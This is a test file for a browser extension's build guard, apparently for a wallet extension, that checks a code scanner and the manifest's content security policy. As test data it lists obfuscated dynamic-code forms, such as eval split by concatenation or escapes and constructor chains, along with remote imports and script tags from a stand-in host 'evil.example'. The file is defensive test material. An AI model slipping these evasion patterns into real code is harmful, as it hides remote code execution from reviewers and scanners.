import { describe, expect, it } from "vitest";
import { readFileSync } from "node:fs";
import { checkManifestCsp, checkManifestExternal, foldStringConcat, scanCode } from "../buildGuard";

const BT = String.fromCharCode(96);

const rules = (code: string) => scanCode(code).map((h) => h.rule);

describe("R5 build guard: indirect eval and dynamic code forms", () => {
  const bad: [string, string][] = [
    ["direct eval", "eval(x)"],
    ["eval with optional call", "eval?.(x)"],
    ["PoC: globalThis[\"ev\" + \"al\"]", 'globalThis["ev" + "al"]("x")'],
    ["split over three parts", "window['e' + 'v' + 'al'](x)"],
    ["template pieces", "self[" + BT + "ev" + BT + " + " + BT + "al" + BT + "](x)"],
    ["bracket eval", 'globalThis["eval"](x)'],
    ["member eval", "window.eval(x)"],
    ["escaped name", 'globalThis["\\x65val"](x)'],
    ["escaped identifier", "\\u0065val(x)"],
    ["Function constructor", "new Function('return 1')"],
    ["Function call", 'Function("return 1")()'],
    ["Function via concat", 'globalThis["Fun" + "ction"]("return 1")()'],
    ["constructor call", '(() => {}).constructor("return 1")()'],
    ["constructor bracket call", '([])["constructor"]["constructor"]("return 1")()'],
    ["optional-chained eval", 'globalThis?.["eval"](x)'],
    ["optional-chained computed global", "globalThis?.[k](x)"],
    ["computed global property", "globalThis[name](x)"],
    ["computed window property", "window[a + b](x)"],
    ["string setTimeout", 'setTimeout("alert(1)", 0)'],
    ["string setInterval", "setInterval('x()', 10)"],
    ["computed dynamic import", "import(moduleUrl)"],
    ["remote import", 'import("https://evil.example/x.js")'],
    ["remote static import", 'import x from "https://evil.example/x.js";'],
    ["importScripts", 'importScripts("x.js")'],
    ["remote script tag", '<script src="https://evil.example/x.js"></script>'],
    ["inline script tag", "<script>alert(1)</script>"],
    ["external message listener", "chrome.runtime.onMessageExternal.addListener(f)"],
    ["external connect listener", "chrome.runtime.onConnectExternal.addListener(f)"],
  ];
  for (const [name, code] of bad) it("flags " + name, () => { expect(rules(code).length, code).toBeGreaterThan(0); });

  const good = [
    "function f() { return 1 }",
    "const e = globalThis; e.crypto.getRandomValues(new Uint8Array(1));",
    "globalThis.crypto.subtle.digest('SHA-256', b)",
    "window.close(); self.postMessage(1)",
    'const a = "0x" + "0".repeat(24)',
    "super([" + BT + 'Function "' + "\${e}" + '" does not contain any outputs' + BT + "])",
    "setTimeout(() => f(), 10); setInterval(tick, 1000)",
    'import("./chunk.js")',
    '<script type="module" crossorigin src="/assets/popup.js"></script>',
    "be.constructor = at; x.constructor.prototype",
    "typeof window.document",
  ];
  for (const code of good) it("allows " + code.slice(0, 40), () => { expect(rules(code)).toEqual([]); });

  it("folds string concatenations", () => {
    expect(foldStringConcat('a["ev" + "al"]')).toBe('a["eval"]');
    expect(foldStringConcat("'a' + \"b\" + 'c'")).toBe('"abc"');
  });
});

describe("R5 build guard: manifest CSP", () => {
  const manifest = JSON.parse(readFileSync(new URL("../public/manifest.json", import.meta.url), "utf8"));
  const withCsp = (csp: string | undefined) => ({ ...manifest, content_security_policy: csp === undefined ? undefined : { extension_pages: csp } });
  const base: string = manifest.content_security_policy.extension_pages;

  it("accepts the shipped manifest", () => { expect(checkManifestCsp(manifest)).toEqual([]); });
  it("rejects a missing CSP", () => { expect(checkManifestCsp(withCsp(undefined)).length).toBeGreaterThan(0); });
  it("rejects unsafe-eval", () => { expect(checkManifestCsp(withCsp(base.replace("script-src 'self'", "script-src 'self' 'unsafe-eval'"))).length).toBeGreaterThan(0); });
  it("rejects wasm-unsafe-eval", () => { expect(checkManifestCsp(withCsp(base.replace("script-src 'self'", "script-src 'self' 'wasm-unsafe-eval'"))).length).toBeGreaterThan(0); });
  it("rejects unsafe-inline styles or scripts", () => { expect(checkManifestCsp(withCsp(base.replace("style-src 'self'", "style-src 'self' 'unsafe-inline'"))).length).toBeGreaterThan(0); });
  it("rejects a remote script source", () => { expect(checkManifestCsp(withCsp(base.replace("script-src 'self'", "script-src 'self' https://cdn.example"))).length).toBeGreaterThan(0); });
  it("rejects a script-src wildcard", () => { expect(checkManifestCsp(withCsp(base.replace("script-src 'self'", "script-src *"))).length).toBeGreaterThan(0); });
  it("rejects object-src other than none", () => { expect(checkManifestCsp(withCsp(base.replace("object-src 'none'", "object-src 'self'"))).length).toBeGreaterThan(0); });
  it("rejects a missing object-src when default-src allows objects", () => {
    expect(checkManifestCsp(withCsp("default-src 'self'; script-src 'self'")).length).toBeGreaterThan(0);
  });
  it("connect-src allows only the reviewed WalletConnect hosts besides the RPC policy", () => {
    expect(base).toContain("wss://relay.walletconnect.com");
    expect(base).toContain("wss://relay.walletconnect.org");
    expect(checkManifestCsp(withCsp(base.replace("connect-src 'self'", "connect-src 'self' wss://evil.example"))).join()).toMatch(/unreviewed/);
    expect(checkManifestCsp(withCsp(base.replace("connect-src 'self'", "connect-src 'self' wss:"))).join()).toMatch(/unreviewed/);
    expect(checkManifestCsp(withCsp(base.replace("connect-src 'self'", "connect-src 'self' https://explorer-api.walletconnect.com"))).join()).toMatch(/unreviewed/);
    expect(checkManifestCsp(withCsp(base.replace("connect-src 'self'", "connect-src 'self' wss://*.walletconnect.com"))).length).toBeGreaterThan(0);
  });
  it("omits externally_connectable, so no site or extension can connect and Chrome shows no manifest warning", () => {
    expect(Object.hasOwn(manifest, "externally_connectable")).toBe(false);
    expect(checkManifestExternal(manifest)).toEqual([]);
    expect(checkManifestExternal({ ...manifest, externally_connectable: { ids: [], matches: [] } }).length).toBeGreaterThan(0);
    expect(checkManifestExternal({ ...manifest, externally_connectable: { matches: ["https://*/*"] } }).length).toBeGreaterThan(0);
    expect(checkManifestExternal({ ...manifest, externally_connectable: { ids: ["*"] } }).length).toBeGreaterThan(0);
  });
  it("rejects a loose worker-src", () => { expect(checkManifestCsp(withCsp(base + "; worker-src https:")).length).toBeGreaterThan(0); });
});
